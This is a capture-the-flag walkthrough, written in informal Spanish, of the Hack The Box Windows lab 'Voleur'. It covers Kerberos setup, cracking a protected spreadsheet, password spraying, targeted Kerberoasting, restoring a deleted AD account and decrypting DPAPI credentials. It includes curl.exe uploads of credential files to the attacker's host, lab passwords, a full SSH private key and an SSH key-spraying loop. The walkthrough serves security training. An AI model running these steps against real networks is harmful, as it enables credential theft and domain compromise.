---
hidden: true
icon: microsoft
---

# Voleur

{% embed url="https://app.hackthebox.com/machines/voleur" %}

{% hint style="warning" %}
**Skills:**

*
{% endhint %}

As is common in real life Windows pentests, you will start the Voleur box with credentials for the following account: ryan.naylor / HollowOct31Nyt

## Reconnaissance&#x20;

ceation esapce de travail

```bash
mkt {nmap,content,script,exploit}

ping -c 1 10.129.232.130
```

<figure><img src="../../.gitbook/assets/image (2997).png" alt=""><figcaption></figcaption></figure>

vamos as scan nmap

```bash
nmap -p- --open -sS -n -Pn --min-rate 5000 -vvv 10.129.232.130 -oG allPorts
```

hay todos estos puertos

> 53,88,135,139,389,445,464,593,636,2222,3268,3269,5985,9389,49664,49668,58565,58566,58577,58585,58604

<figure><img src="../../.gitbook/assets/image (2998).png" alt=""><figcaption></figcaption></figure>

scan versiones

```bash
nmap -sCV -p53,88,135,139,389,445,464,593,636,2222,3268,3269,5985,9389,49664,49668,58565,58566,58577,58585,58604 10.129.232.130 -oN targeted
```

<figure><img src="../../.gitbook/assets/image (2999).png" alt=""><figcaption></figcaption></figure>

vmaos a poner el hostse netc hos

```bash
echo '10.129.232.130 dc.voleur.htb voleur.htb' >> /etc/hosts
```

vemos que nos nos podemos auth desde smb ni kerberos y hay bastantes prob asi que vammso a sincronizar la hora primero de todo

```bash
faketime "$(rdate -n 10.129.232.130 -p | awk '{print $2, $3, $4}' | date -f - "+%Y-%m-%d %H:%M:%S")" zsh
```

despues vamos a poner estaconifig en kerberos /etc/krb5.conf

```bash
[libdefaults]
    default_realm = VOLEUR.HTB
    dns_lookup_kdc = false
    dns_lookup_realm = false

[realms]
    VOLEUR.HTB = {
        kdc = dc.voleur.htb
        admin_server = dc.voleur.htb
    }

[domain_realm]
    .voleur.htb = VOLEUR.HTB
    voleur.htb = VOLEUR.HTB
```

vamos a recuperar el TGT de mi usuario

```bash
getTGT.py 'voleur.htb/ryan.naylor:HollowOct31Nyt' -dc-ip 10.129.232.130
```

y exportamos el ticket&#x20;

```bash
export KRB5CCNAME=/workspace/content/ryan.naylor.ccache
```

<figure><img src="../../.gitbook/assets/image (3000).png" alt=""><figcaption></figcaption></figure>

y nos conectmoas&#x20;

```bash
smbclient.py -k -no-pass VOLEUR.HTB/ryan.naylor@dc.voleur.htb
```

y despues usaremos smbclient.py para conectarnsde impacket

<figure><img src="../../.gitbook/assets/image (3001).png" alt=""><figcaption></figcaption></figure>

con el comando siguientes listamos los shares disponibles y vmeos que hay la carpteta IT, HR y Finance y solo tenemeos acceso a la carpeta IT

```bash
shares

use IT
```

<figure><img src="../../.gitbook/assets/image (3011).png" alt=""><figcaption></figcaption></figure>

hay un archivo Access\_Review.xlsx que vamos a recuperar&#x20;

```bash
get Access_Review.xlsx
```

<figure><img src="../../.gitbook/assets/image (3016).png" alt=""><figcaption></figcaption></figure>

si intetmoas abrirlo vmeos que tien contraseña

<figure><img src="../../.gitbook/assets/image (3019).png" alt=""><figcaption></figcaption></figure>

vamos a usar office to jogn para crack

```bash
office2john.py Access_Review.xlsx
```

nos devuelve este hash

{% code overflow="wrap" %}
```bash
Access_Review.xlsx:$office$*2013*100000*256*16*a80811402788c037b50df976864b33f5*500bd7e833dffaa28772a49e987be35b*7ec993c47ef39a61e86f8273536decc7d525691345004092482f9fd59cfa111c
```
{% endcode %}

y crackeamos&#x20;

{% code overflow="wrap" %}
```bash
john --wordlist=`fzf-wordlists` hash
```
{% endcode %}

la contraseña era football1

<figure><img src="../../.gitbook/assets/image (3028).png" alt=""><figcaption></figcaption></figure>

y vemoa quhe hay el contneido siguiente hay users contraseñas&#x20;

<figure><img src="../../.gitbook/assets/image (3029).png" alt=""><figcaption></figcaption></figure>

en este caos estos users

{% code overflow="wrap" %}
```bash
Ryan.Naylor
Marie.Bryant
Lacey.Miller
Todd.Wolfe
Jeremy.Combs
Administrator
```
{% endcode %}

y estas pass

{% code overflow="wrap" %}
```bash
NightT1meP1dg3on14
M1XyC9pW7qT5Vn
N5pXyW1VqM7CZ8
```
{% endcode %}

vamos a probar todos los usuarios a ver si hay esta password&#x20;

vamos a hacerr brute force&#x20;

{% code overflow="wrap" %}
```bash
nxc smb 10.129.232.130 -u users -p passwords -k --continue-on-success
```
{% endcode %}

y encontramos ods cuentas vlaidas&#x20;

> svc\_ldap:M1XyC9pW7qT5Vn
>
> svc\_iis:N5pXyW1VqM7CZ8

<figure><img src="../../.gitbook/assets/image (3030).png" alt=""><figcaption></figcaption></figure>

vamos a lanzar un bloodhound&#x20;

{% code overflow="wrap" %}
```bash
bloodhound-python -u ryan.naylor -p HollowOct31Nyt -k -ns 10.129.232.130 -c All -d voleur.htb --zip
```
{% endcode %}

y vemos que el usuario svc ldap puede write spn al user svc winrm y generic wirte al usuario lacey miller&#x20;

<figure><img src="../../.gitbook/assets/image (3031).png" alt=""><figcaption></figcaption></figure>

vamos a kerberoas al usuario svc win rm y lacey miler

{% code overflow="wrap" %}
```bash
targetedKerberoast.py -k --no-pass -d 'voleur.htb' --dc-host dc.voleur.htb
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3032).png" alt=""><figcaption></figcaption></figure>

crackeamos&#x20;

{% code overflow="wrap" %}
```bash
john --wordlist=`fzf-wordlists` hashes
```
{% endcode %}

y lapass es de svc winrm  AFireInsidedeOzarctica980219afi

<figure><img src="../../.gitbook/assets/image (3033).png" alt=""><figcaption></figcaption></figure>

vamos a recuperar el TGT  de este usuario svc\_winrm

{% code overflow="wrap" %}
```bash
getTGT.py voleur.htb/'svc_winrm':'AFireInsidedeOzarctica980219afi'

export KRB5CCNAME=svc_winrm.ccache
```
{% endcode %}

vamos a conectarnos y recupermoas el flag

{% code overflow="wrap" %}
```bash
evil-winrm -i dc.voleur.htb -u svc_winrm -r voleur.htb -k svc_winrm.ccache
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3036).png" alt=""><figcaption></figcaption></figure>

vemos que este ususrio esta en el gurpo restore users

<figure><img src="../../.gitbook/assets/image (3040).png" alt=""><figcaption></figcaption></figure>

y tambien vemos que en el directorio de home hay un usuario todd.wolfe&#x20;

<figure><img src="../../.gitbook/assets/image (3041).png" alt=""><figcaption></figcaption></figure>

vmaos a restart este usuario&#x20;

{% code overflow="wrap" %}
```
ldap_shell.py voleur.htb/svc_ldap@dc.voleur.htb -no-pass -k
```
{% endcode %}

que en el xcel nos decia que estava desactivado&#x20;

<figure><img src="../../.gitbook/assets/image (3042).png" alt=""><figcaption></figcaption></figure>

y tenea esta contrasea

{% code overflow="wrap" %}
```bash
Todd.Wolfe:NightT1meP1dg3on14
```
{% endcode %}

{% code overflow="wrap" %}
```bash
bloodyAD --host dc.voleur.htb -d voleur.htb -u 'svc_ldap' -p 'M1XyC9pW7qT5Vn' -k set restore 'todd.wolfe'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3043).png" alt=""><figcaption></figcaption></figure>

Y vemos que se ha activado

{% code overflow="wrap" %}
```bash
nxc ldap 10.129.232.130 -u 'todd.wolfe' -p 'NightT1meP1dg3on14' -k
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3044).png" alt=""><figcaption></figcaption></figure>

recupermoas el TGT

{% code overflow="wrap" %}
```bash
getTGT.py 'voleur.htb/todd.wolfe:NightT1meP1dg3on14' -dc-ip 10.129.232.130

export KRB5CCNAME=/workspace/content/TGT/todd.wolfe.ccache
```
{% endcode %}

y nos conectmoas

{% code overflow="wrap" %}
```bash
evil-winrm -i dc.voleur.htb -u todd.wolfe -r voleur.htb -k todd.wolfe.ccache
```
{% endcode %}

vemos que en la caprtea IT hay una caprte secon line support con un arcgived user con los ficheor de mi usairoo que estaba archivado&#x20;

<figure><img src="../../.gitbook/assets/image (3045).png" alt=""><figcaption></figcaption></figure>

y si vamos a esta ruta tendriamos el archivo las credentials

{% code overflow="wrap" %}
```bash
C:\IT\Second-Line Support\Archived Users\todd.wolfe\Appdata\Local\microsoft\credentials\DFBE70A7E5CC19A398EBF1B96859CE5D
C:\IT\Second-Line Support\Archived Users\todd.wolfe\Appdata\ROaming\Microsoft\Credentials\772275FAD58525253490A9B0039791D3
```
{% endcode %}

que equivale a esto

* DFBE70A7E5CC19A398EBF1B96859CE5D
* 772275FAD58525253490A9B0039791D3

<figure><img src="../../.gitbook/assets/image (3046).png" alt=""><figcaption></figcaption></figure>

y despues la key&#x20;

{% code overflow="wrap" %}
```bash
ls -r -force .\Roaming\Microsoft\Protect\ | ? { $_.Name -notin $('CREDHIST', 'Preferred', 'SYNCHIST') } | select -expand fullname
```
{% endcode %}

y contramos esto&#x20;

{% code overflow="wrap" %}
```bash
C:\IT\Second-Line Support\Archived Users\todd.wolfe\Appdata\Roaming\Microsoft\Protect\S-1-5-21-3927696377-1337352550-2781715495-1110\08949382-13
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3047).png" alt=""><figcaption></figcaption></figure>

nso lo tramemos a nuestro equipo

{% code overflow="wrap" %}
```bash
python3 -m uploadserver 8000
```
{% endcode %}

y lo tranferimos

{% code overflow="wrap" %}
```bash
curl.exe -F 'files=@C:\IT\Second-Line Support\Archived Users\todd.wolfe\Appdata\Local\microsoft\credentials\DFBE70A7E5CC19A398EBF1B96859CE5D' http://10.10.15.2:8000/upload

curl.exe -F 'files=@C:\IT\Second-Line Support\Archived Users\todd.wolfe\Appdata\ROaming\Microsoft\Credentials\772275FAD58525253490A9B0039791D3' http://10.10.15.2:8000/upload

curl.exe -F 'files=@C:\IT\Second-Line Support\Archived Users\todd.wolfe\Appdata\Roaming\Microsoft\Protect\S-1-5-21-3927696377-1337352550-2781715495-1110\08949382-134f-4c63-b93c-ce52efc0aa88' http://10.10.15.2:8000/upload
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3048).png" alt=""><figcaption></figcaption></figure>

y recuperamos el sid asi S-1-5-21-3927696377-1337352550-2781715495-1110

{% code overflow="wrap" %}
```bash
whoami /all
```
{% endcode %}

consegumios la key&#x20;

{% code overflow="wrap" %}
```bash
dpapi.py masterkey -file 08949382-134f-4c63-b93c-ce52efc0aa88 -password 'NightT1meP1dg3on14' -sid S-1-5-21-3927696377-1337352550-2781715495-1110
```
{% endcode %}

cosengu,os esta key&#x20;

* 0xd2832547d1d5e0a01ef271ede2d299248d1cb0320061fd5355fea2907f9cf879d10c9f329c77c4fd0b9bf83a9e240ce2b8a9dfb92a0d15969ccae6f550650a83

<figure><img src="../../.gitbook/assets/image (3049).png" alt=""><figcaption></figcaption></figure>

y ahora desncriptamos

{% code overflow="wrap" %}
```
dpapi.py credential -file 772275FAD58525253490A9B0039791D3 -key '0xd2832547d1d5e0a01ef271ede2d299248d1cb0320061fd5355fea2907f9cf879d10c9f329c77c4fd0b9bf83a9e240ce2b8a9dfb92a0d15969ccae6f550650a83'
```
{% endcode %}

y obtenemso la password&#x20;

* jeremy.combs:qT3V9pLXyN7W4m

<figure><img src="../../.gitbook/assets/image (3050).png" alt=""><figcaption></figcaption></figure>

y nos conetamos&#x20;

{% code overflow="wrap" %}
```bash
evil-winrm -i dc.voleur.htb -u jeremy.combs -r voleur.htb -k jeremy.combs.ccache
```
{% endcode %}

en la carpteta IT vremos que en Third-Line Support hay 3 arcghivos y una clave id rsa

<figure><img src="../../.gitbook/assets/image (3051).png" alt=""><figcaption></figcaption></figure>

esta es la id\_rsa

{% code overflow="wrap" %}
```bash
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAABlwAAAAdzc2gtcn
NhAAAAAwEAAQAAAYEAqFyPMvURW/qbyRlemAMzaPVvfR7JNHznL6xDHP4o/hqWIzn3dZ66
P2absMgZy2XXGf2pO0M13UidiBaF3dLNL7Y1SeS/DMisE411zHx6AQMepj0MGBi/c1Ufi7
rVMq+X6NJnb2v5pCzpoyobONWorBXMKV9DnbQumWxYXKQyr6vgSrLd3JBW6TNZa3PWThy9
wrTROegdYaqCjzk3Pscct66PhmQPyWkeVbIGZAqEC/edfONzmZjMbn7duJwIL5c68MMuCi
9u91MA5FAignNtgvvYVhq/pLkhcKkh1eiR01TyUmeHVJhBQLwVzcHNdVk+GO+NzhyROqux
haaVjcO8L3KMPYNUZl/c4ov80IG04hAvAQIGyNvAPuEXGnLEiKRcNg+mvI6/sLIcU5oQkP
JM7XFlejSKHfgJcP1W3MMDAYKpkAuZTJwSP9ISVVlj4R/lfW18tKiiXuygOGudm3AbY65C
lOwP+sY7+rXOTA2nJ3qE0J8gGEiS8DFzPOF80OLrAAAFiIygOJSMoDiUAAAAB3NzaC1yc2
EAAAGBAKhcjzL1EVv6m8kZXpgDM2j1b30eyTR85y+sQxz+KP4aliM593Weuj9mm7DIGctl
1xn9qTtDNd1InYgWhd3SzS+2NUnkvwzIrBONdcx8egEDHqY9DBgYv3NVH4u61TKvl+jSZ2
9r+aQs6aMqGzjVqKwVzClfQ520LplsWFykMq+r4Eqy3dyQVukzWWtz1k4cvcK00TnoHWGq
go85Nz7HHLeuj4ZkD8lpHlWyBmQKhAv3nXzjc5mYzG5+3bicCC+XOvDDLgovbvdTAORQIo
JzbYL72FYav6S5IXCpIdXokdNU8lJnh1SYQUC8Fc3BzXVZPhjvjc4ckTqrsYWmlY3DvC9y
jD2DVGZf3OKL/NCBtOIQLwECBsjbwD7hFxpyxIikXDYPpryOv7CyHFOaEJDyTO1xZXo0ih
34CXD9VtzDAwGCqZALmUycEj/SElVZY+Ef5X1tfLSool7soDhrnZtwG2OuQpTsD/rGO/q1
zkwNpyd6hNCfIBhIkvAxczzhfNDi6wAAAAMBAAEAAAGBAIrVgPSZaI47s5l6hSm/gfZsZl
p8N5lD4nTKjbFr2SvpiqNT2r8wfA9qMrrt12+F9IInThVjkBiBF/6v7AYHHlLY40qjCfSl
ylh5T4mnoAgTpYOaVc3NIpsdt9zG3aZlbFR+pPMZzAvZSXTWdQpCDkyR0QDQ4PY8Li0wTh
FfCbkZd+TBaPjIQhMd2AAmzrMtOkJET0B8KzZtoCoxGWB4WzMRDKPbAbWqLGyoWGLI1Sj1
MPZareocOYBot7fTW2C7SHXtPFP9+kagVskAvaiy5Rmv2qRfu9Lcj2TfCVXdXbYyxTwoJF
ioxGl+PfiieZ6F8v4ftWDwfC+Pw2sD8ICK/yrnreGFNxdPymck+S8wPmxjWC/p0GEhilK7
wkr17GgC30VyLnOuzbpq1tDKrCf8VA4aZYBIh3wPfWFEqhlCvmr4sAZI7B+7eBA9jTLyxq
3IQpexpU8BSz8CAzyvhpxkyPXsnJtUQ8OWph1ltb9aJCaxWmc1r3h6B4VMjGILMdI/KQAA
AMASKeZiz81mJvrf2C5QgURU4KklHfgkSI4p8NTyj0WGAOEqPeAbdvj8wjksfrMC004Mfa
b/J+gba1MVc7v8RBtKHWjcFe1qSNSW2XqkQwxKb50QD17TlZUaOJF2ZSJi/xwDzX+VX9r+
vfaTqmk6rQJl+c3sh+nITKBN0u7Fr/ur0/FQYQASJaCGQZvdbw8Fup4BGPtxqFKETDKC09
41/zTd5viNX38LVig6SXhTYDDL3eyT5DE6SwSKleTPF+GsJLgAAADBANMs31CMRrE1ECBZ
sP+4rqgJ/GQn4ID8XIOG2zti2pVJ0dx7I9nzp7NFSrE80Rv8vH8Ox36th/X0jme1AC7jtR
B+3NLjpnGA5AqcPklI/lp6kSzEigvBl4nOz07fj3KchOGCRP3kpC5fHqXe24m3k2k9Sr+E
a29s98/18SfcbIOHWS4AUpHCNiNskDHXewjRJxEoE/CjuNnrVIjzWDTwTbzqQV+FOKOXoV
B9NzMi0MiCLy/HJ4dwwtce3sssxUk7pQAAAMEAzBk3mSKy7UWuhHExrsL/jzqxd7bVmLXU
EEju52GNEQL1TW4UZXVtwhHYrb0Vnu0AE+r/16o0gKScaa+lrEeQqzIARVflt7ZpJdpl3Z
fosiR4pvDHtzbqPVbixqSP14oKRSeswpN1Q50OnD11tpIbesjH4ZVEXv7VY9/Z8VcooQLW
GSgUcaD+U9Ik13vlNrrZYs9uJz3aphY6Jo23+7nge3Ui7ADEvnD3PAtzclU3xMFyX9Gf+9
RveMEYlXZqvJ9PAAAADXN2Y19iYWNrdXBAREMBAgMEBQ==
-----END OPENSSH PRIVATE KEY-----
```
{% endcode %}

vamos a probasr todos los uusarios

{% code overflow="wrap" %}
```bash
while IFS= read -r user; do
    echo "[*] Testing user: $user"

    ssh -i id_rsa \
        -p 2222 \
        -o BatchMode=yes \
        -o StrictHostKeyChecking=no \
        -o ConnectTimeout=5 \
        "$user@10.129.232.130" "exit" 2>/dev/null \
        && echo "[+] SUCCESS: $user" && break

done < users
```
{% endcode %}

es del usuario svc\_backup&#x20;

y nos conectrmoas

{% code overflow="wrap" %}
```bash
ssh svc_backup@10.129.232.130 -p 2222 -i id_rsa
```
{% endcode %}

